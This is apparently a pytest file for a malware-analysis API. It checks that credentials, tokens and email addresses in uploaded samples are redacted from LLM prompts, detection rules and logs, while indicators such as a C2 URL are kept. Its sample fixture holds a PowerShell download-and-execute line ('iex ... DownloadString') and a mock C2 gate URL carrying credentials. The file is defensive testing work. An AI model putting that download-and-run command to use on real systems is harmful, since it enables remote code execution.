"""A credential or an email local part in a file stays in the local report."""

from __future__ import annotations

import json
import logging

import pytest
from fastapi.testclient import TestClient

from verdict_api.detections import build_detection_pack
from verdict_api.detections.validate import validate_sigma, validate_yara
from verdict_api.enrichment.redact import scrub_text, strip_url
from verdict_api.main import app
from verdict_api.schemas.analysis import AnalysisResult, LlmVerdict

from .test_analyze_llm_chain import installed_client  # noqa: F401

_SECRETS = ["zz9canarypass", "zz9canarytoken", "zz9canaryfrag", "zz9canaryperson",
            "5f4dcc3b5aa765d61d8327deb882cf99"]
_C2 = "http://files.example.com/gate.php"
_SAMPLE = (
    f"fetch http://admin:{_SECRETS[0]}@files.example.com/gate.php?key={_SECRETS[1]}"
    f"&h={_SECRETS[4]}#{_SECRETS[2]}\n"
    f"write to {_SECRETS[3]}@mail.example.com\n"
    "iex((New-Object Net.WebClient).DownloadString('x'))\n"
).encode()


@pytest.mark.parametrize("url,expected", [
    ("http://a:b@example.com/x?y=1#z", "http://example.com/x"),
    ("http://a:b@example.com", "http://example.com"),
    ("http://example.com?y=1", "http://example.com"),
    ("http://[2001:db8::1]:8080/x?y", "http://[2001:db8::1]:8080/x"),
    ("ftp://a:b@example.com/x", "ftp://example.com/x"),
    ("http://user:pa/ss@example.com/x", "http://[redacted]"),
    ("http://example.com/a@b", "http://example.com/a@b"),
    ("http://example.com:81/a@b", "http://example.com:81/a@b"),
    (_C2, _C2),
])
def test_strip_url(url, expected):
    assert strip_url(url) == expected


@pytest.mark.parametrize("text,expected", [
    ("mail ann.lee@example.com now", "mail ***@example.com now"),
    ("no address here @ all", "no address here @ all"),
    ("see hxxp://a:b@example.com/?q=1 end", "see hxxp://example.com/ end"),
])
def test_scrub_text(text, expected):
    assert scrub_text(text) == expected


def test_scrubbing_long_junk_is_quick():
    for junk in ("a" * 200_000, "a@" * 100_000, "x://" * 50_000, "a." * 100_000):
        scrub_text(junk)


def test_a_secret_reaches_no_sink(installed_client, caplog):  # noqa: F811
    reply = json.dumps({"label": "suspicious", "confidence": 0.8, "summary": "s"})
    client = installed_client([reply, "narrative", "# Report"])
    with caplog.at_level(logging.DEBUG):
        response = TestClient(app).post("/v1/analyze", files={"file": ("a.ps1", _SAMPLE)})
    assert response.status_code == 200, response.text
    report = AnalysisResult.model_validate(response.json())
    pack = build_detection_pack(report)

    prompts = json.dumps([c["messages"] for c in client.messages.calls])
    rules = "\n".join(r.content + r.coverage for r in pack.rules)
    assert len(client.messages.calls) == 3
    for secret in _SECRETS:
        for sink, text in (("prompts", prompts), ("rules", rules), ("logs", caplog.text)):
            assert secret not in text, (sink, secret)
    # The indicator itself survives, and the local report keeps what was found.
    assert _C2 in rules and _C2 in prompts
    assert any(_SECRETS[1] in u for u in report.iocs.urls)
    assert report.iocs.emails == [f"{_SECRETS[3]}@mail.example.com"]
    for rule in pack.rules:
        if rule.format == "yara":
            assert validate_yara(rule.content) is not False
        if rule.format == "sigma":
            assert validate_sigma(rule.content) is not False


def test_userinfo_is_not_taken_for_an_email():
    response = TestClient(app).post(
        "/v1/analyze", files={"file": ("a.txt", b"http://u:p4ss@files.example.com/x\n")}
    )
    assert response.json()["iocs"]["emails"] == []


def test_a_pack_with_no_usable_indicator_still_compiles():
    response = TestClient(app).post(
        "/v1/analyze", files={"file": ("a.txt", b"write to someone@example.invalid\n")}
    )
    verdict = LlmVerdict(label="suspicious", confidence=0.5, summary="s",
                         model="m", latency_ms=0, cost_usd=0.0)
    report = AnalysisResult.model_validate(response.json()).model_copy(
        update={"verdict": verdict}
    )
    pack = build_detection_pack(report)
    for rule in pack.rules:
        assert "someone@" not in rule.content
        if rule.format == "yara":
            assert validate_yara(rule.content) is not False


def test_a_domain_also_written_openly_is_kept(installed_client):  # noqa: F811
    data = (
        b"one http://c2.example.net/gate two http://c2.example.net@cdn.example.org/x "
        b"three http://onlysecret.example.net@cdn.example.org/y\n"
    )
    installed_client([json.dumps({"label": "suspicious", "confidence": 0.8, "summary": "s"}),
                      "n", "# r"])
    response = TestClient(app).post("/v1/analyze", files={"file": ("a.txt", data)})
    result = AnalysisResult.model_validate(response.json())
    assert result.credential_only == ["onlysecret.example.net"]
    rules = " ".join(r.content for r in build_detection_pack(result).rules)
    assert "c2.example.net" in rules
    assert "onlysecret" not in rules


def test_an_address_in_the_file_name_reaches_no_rule(installed_client):  # noqa: F811
    installed_client([json.dumps({"label": "suspicious", "confidence": 0.8, "summary": "s"}),
                      "n", "# r"])
    response = TestClient(app).post(
        "/v1/analyze",
        files={"file": ("zz9canaryperson@example.com.txt", b"see http://example.net/a\n")},
    )
    rules = build_detection_pack(AnalysisResult.model_validate(response.json())).rules
    assert rules
    assert not any("zz9canary" in r.model_dump_json() for r in rules)
